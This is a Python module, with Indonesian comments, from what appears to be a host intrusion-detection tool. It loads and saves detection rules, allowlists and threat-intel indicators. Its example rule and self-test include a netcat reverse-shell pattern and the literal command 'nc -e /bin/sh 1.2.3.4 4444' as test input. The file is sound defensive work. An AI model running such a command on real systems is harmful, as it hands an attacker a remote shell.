"""rules.py — aturan deteksi eksternal (JSON/YAML) + allowlist.

Aturan ditulis tanpa mengubah kode. Berkas dimuat relatif ke direktori ini
(dapat di-override lewat NW_RULES_FILE / NW_ALLOWLIST_FILE).

Format rule (array):
  {
    "name": "netcat_reverse_shell",
    "severity": "high",
    "source": "exec",           # exec | journal | network
    "match": "(?i)\\bnc\\b.*-e",
    "threshold": 1,             # jumlah match minimum
    "window": 15,               # menit (opsional, default 15)
    "message": "netcat -e (possible reverse shell)"
  }

Format allowlist (objek):
  {"ips": ["10.0.0.5"], "procs": ["backup"], "rules": ["conn_spike"], "paths": ["^/etc/ssl/"]}
  - ips/procs/rules: exact match; paths: regex pada path.

Format threat-intel lokal (objek) — NW_IOC_FILE / iocs.json:
  {"domains": ["evil.tk"], "ips": ["203.0.113.9"], "regex": ["(?i)\\.top$"]}
"""
import json
import os
import re

_HERE = os.path.dirname(os.path.abspath(__file__))
DEFAULT_RULES = os.environ.get("NW_RULES_FILE", os.path.join(_HERE, "rules.json"))
DEFAULT_ALLOW = os.environ.get("NW_ALLOWLIST_FILE", os.path.join(_HERE, "allowlist.json"))
DEFAULT_IOC = os.environ.get("NW_IOC_FILE", os.path.join(_HERE, "iocs.json"))


def _read(path):
    try:
        with open(path) as f:
            return f.read()
    except OSError:
        return None


def _load_file(path):
    text = _read(path)
    if text is None:
        return None
    if path.endswith((".yml", ".yaml")):
        try:
            import yaml
            return yaml.safe_load(text)
        except ImportError:
            return None
    try:
        return json.loads(text)
    except ValueError:
        return None


def _mtime(path):
    try:
        return os.path.getmtime(path)
    except OSError:
        return None


_rules_cache = (None, [])
_allow_cache = (None, None)
_ioc_cache = (None, None)


def load_rules(path=None):
    """Daftar rule valid; reload otomatis bila berkas berubah."""
    global _rules_cache
    p = path or DEFAULT_RULES
    mt = _mtime(p)
    if mt is not None and _rules_cache[0] == mt:
        return _rules_cache[1]
    data = _load_file(p)
    out = [r for r in (data or []) if isinstance(r, dict) and r.get("match") and r.get("source")]
    _rules_cache = (mt, out)
    return out


def load_allowlist(path=None):
    """Allowlist ternormalisasi (set untuk ips/procs/rules, regex untuk paths)."""
    global _allow_cache
    p = path or DEFAULT_ALLOW
    mt = _mtime(p)
    if _allow_cache[1] is not None and _allow_cache[0] == mt:
        return _allow_cache[1]
    data = _load_file(p)
    data = data if isinstance(data, dict) else {}
    result = {
        "ips": set(data.get("ips") or []),
        "procs": set(data.get("procs") or []),
        "rules": set(data.get("rules") or []),
        "paths": [re.compile(x) for x in (data.get("paths") or [])],
    }
    _allow_cache = (mt, result)
    return result


def load_iocs(path=None):
    """Threat-intel lokal: {"domains":[...], "ips":[...], "regex":[...]}.

    domains/ips = exact (case-insensitive untuk domain); regex diuji ke host.
    """
    global _ioc_cache
    p = path or DEFAULT_IOC
    mt = _mtime(p)
    if _ioc_cache[1] is not None and _ioc_cache[0] == mt:
        return _ioc_cache[1]
    data = _load_file(p)
    data = data if isinstance(data, dict) else {}
    result = {
        "domains": {str(d).lower() for d in (data.get("domains") or [])},
        "ips": set(data.get("ips") or []),
        "regex": [re.compile(x) for x in (data.get("regex") or [])],
    }
    _ioc_cache = (mt, result)
    return result


def matches(rule, value):
    """True bila `value` cocok dengan pola regex rule (pola rusak -> False)."""
    try:
        return re.search(rule["match"], value or "") is not None
    except re.error:
        return False


# ========== Penyimpanan (dipakai editor GUI) ==========
def _compiles(rx):
    try:
        re.compile(rx)
        return True
    except re.error:
        return False


def _atomic_write(path, data):
    """Tulis JSON via file sementara + rename agar tidak korup bila gagal di tengah."""
    tmp = path + ".tmp"
    with open(tmp, "w") as f:
        json.dump(data, f, indent=2, ensure_ascii=False)
        f.write("\n")
    os.replace(tmp, path)


def _strlist(value):
    return [str(x) for x in (value or [])]


def save_rules(items):
    """Simpan daftar rule ke rules.json. ValueError bila ada yang tidak valid."""
    if not isinstance(items, list):
        raise ValueError("rules harus berupa array")
    for r in items:
        if not isinstance(r, dict) or not r.get("name") \
                or r.get("source") not in ("exec", "journal", "network") \
                or not r.get("match") or not _compiles(r["match"]):
            raise ValueError(f"rule tidak valid (butuh name, source exec/journal/network, match regex): {r!r}")
    global _rules_cache
    _atomic_write(DEFAULT_RULES, items)
    _rules_cache = (None, [])
    return DEFAULT_RULES


def save_allowlist(obj):
    """Simpan allowlist ke allowlist.json (ips/procs/rules/paths)."""
    if not isinstance(obj, dict):
        raise ValueError("allowlist harus berupa objek")
    out = {k: _strlist(obj.get(k)) for k in ("ips", "procs", "rules")}
    out["paths"] = _strlist(obj.get("paths"))
    for rx in out["paths"]:
        if not _compiles(rx):
            raise ValueError(f"regex path tidak valid: {rx}")
    global _allow_cache
    _atomic_write(DEFAULT_ALLOW, out)
    _allow_cache = (None, None)
    return DEFAULT_ALLOW


def save_iocs(obj):
    """Simpan threat-intel ke iocs.json (domains/ips/regex)."""
    if not isinstance(obj, dict):
        raise ValueError("iocs harus berupa objek")
    out = {k: _strlist(obj.get(k)) for k in ("domains", "ips", "regex")}
    for rx in out["regex"]:
        if not _compiles(rx):
            raise ValueError(f"regex IoC tidak valid: {rx}")
    global _ioc_cache
    _atomic_write(DEFAULT_IOC, out)
    _ioc_cache = (None, None)
    return DEFAULT_IOC


if __name__ == "__main__":
    import tempfile
    d = tempfile.mkdtemp()
    rp = os.path.join(d, "r.json")
    with open(rp, "w") as f:
        json.dump([{"name": "x", "source": "exec", "match": r"(?i)\bnc\b.*-e"}], f)
    rs = load_rules(rp)
    assert len(rs) == 1, rs
    assert matches(rs[0], "nc -e /bin/sh 1.2.3.4 4444")
    assert not matches(rs[0], "ls -la")
    ap = os.path.join(d, "a.json")
    with open(ap, "w") as f:
        json.dump({"ips": ["10.0.0.5"], "paths": ["^/etc/ssl/"]}, f)
    al = load_allowlist(ap)
    assert "10.0.0.5" in al["ips"] and al["paths"][0].search("/etc/ssl/x.pem")
    ip_ = os.path.join(d, "i.json")
    with open(ip_, "w") as f:
        json.dump({"domains": ["Evil.TK"], "ips": ["203.0.113.9"], "regex": [r"\.top$"]}, f)
    io = load_iocs(ip_)
    assert "evil.tk" in io["domains"] and "203.0.113.9" in io["ips"]
    assert io["regex"][0].search("x.top")
    # roundtrip simpan (arahkan ke temp agar tak menyentuh berkas proyek)
    DEFAULT_RULES, DEFAULT_ALLOW, DEFAULT_IOC = (os.path.join(d, n)
                                                 for n in ("r2.json", "a2.json", "i2.json"))
    save_rules([{"name": "x", "source": "exec", "match": r"(?i)nc -e"}])
    assert load_rules()[0]["name"] == "x"
    save_allowlist({"ips": ["1.1.1.1"], "paths": ["^/etc/"]})
    assert "1.1.1.1" in load_allowlist()["ips"]
    save_iocs({"domains": ["a.tk"], "regex": [r"\.top$"]})
    assert "a.tk" in load_iocs()["domains"]
    try:
        save_rules([{"source": "exec", "match": "("}])   # regex rusak
        raise AssertionError("rule rusak harus ditolak")
    except ValueError:
        pass
    print("[ok] rules.py load/match/allowlist/iocs/save valid")
